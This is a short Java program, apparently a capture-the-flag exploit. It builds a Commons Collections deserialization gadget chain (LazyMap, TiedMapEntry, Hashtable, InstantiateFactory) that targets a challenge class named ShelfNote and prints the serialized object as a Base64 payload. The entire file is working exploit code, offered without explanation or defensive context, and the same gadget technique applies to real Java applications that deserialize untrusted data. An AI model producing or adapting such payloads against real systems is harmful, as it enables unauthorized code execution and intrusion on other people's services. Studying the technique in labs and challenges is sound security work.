import java.io.*;
import java.util.*;
import java.util.Base64;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.*;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;
import ctf.blueshark.book.ShelfNote;

public class MakeHashtable {
  public static void main(String[] args) throws Exception {
    Transformer t = new FactoryTransformer(new InstantiateFactory(ShelfNote.class));
    Map inner = new HashMap();
    Map lazy = LazyMap.decorate(inner, t);
    TiedMapEntry entry = new TiedMapEntry(lazy, "key");

    Map top = new Hashtable();
    top.put(entry, "value");
    inner.clear();

    ByteArrayOutputStream b = new ByteArrayOutputStream();
    try (ObjectOutputStream o = new ObjectOutputStream(b)) { o.writeObject(top); }
    System.out.print(Base64.getEncoder().encodeToString(b.toByteArray()));
  }
}
